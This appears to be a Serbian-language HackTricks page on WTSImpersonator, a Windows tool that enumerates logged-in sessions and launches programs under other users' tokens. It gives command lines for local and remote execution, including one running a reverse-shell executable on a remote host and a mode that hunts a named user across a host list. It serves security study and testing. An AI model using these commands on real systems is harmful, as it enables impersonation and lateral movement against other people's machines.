# WTS Impersonator

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator**, autora Omrija Basa, koristi Windows Terminal Services API-je dostupne preko RPC imenovane cevi `\\pipe\LSM_API_service` za nabrajanje prijavljenih sesija i pokretanje procesa sa tokenom izabranog korisnika. Podržava lokalno nabrajanje i izvršavanje, kao i udaljene tokove rada zasnovane na usluzi.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>Osnovne funkcije

Njegov tok lokalnog izvršavanja koristi sledeći niz API-ja:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>Moduli i upotreba

- **Nabrajanje korisnika:** Alat može da nabraja sesije na lokalnom ili udaljenom hostu.

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - Za udaljeni host navedite IP adresu ili ime hosta:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **Izvršavanje komandi:** Moduli `exec` i `exec-remote` zahtevaju kontekst usluge. Microsoft navodi da `WTSQueryUserToken` zahteva da pozivalac radi kao `LocalSystem` uz privilegiju `SE_TCB_NAME`.<sup>[[2]](#references)</sup>

  - Lokalno izvršavanje komandi:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - PsExec može da pokrene komandnu liniju kao `LocalSystem` radi testiranja:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **Udaljeno izvršavanje komandi:** Udaljeni režim kreira uslugu na ciljnom sistemu, slično kao PsExec, pa su za to potrebna prava za instaliranje i pokretanje te usluge.<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **Pronalaženje korisnika:** Modul `user-hunter` pretražuje listu hostova u potrazi za sesijom imenovanog korisnika i pokušava da izvrši zadati program u tom kontekstu.<sup>[[1]](#references)</sup>
  - Primer upotrebe:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: funkcija `WTSQueryUserToken`](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
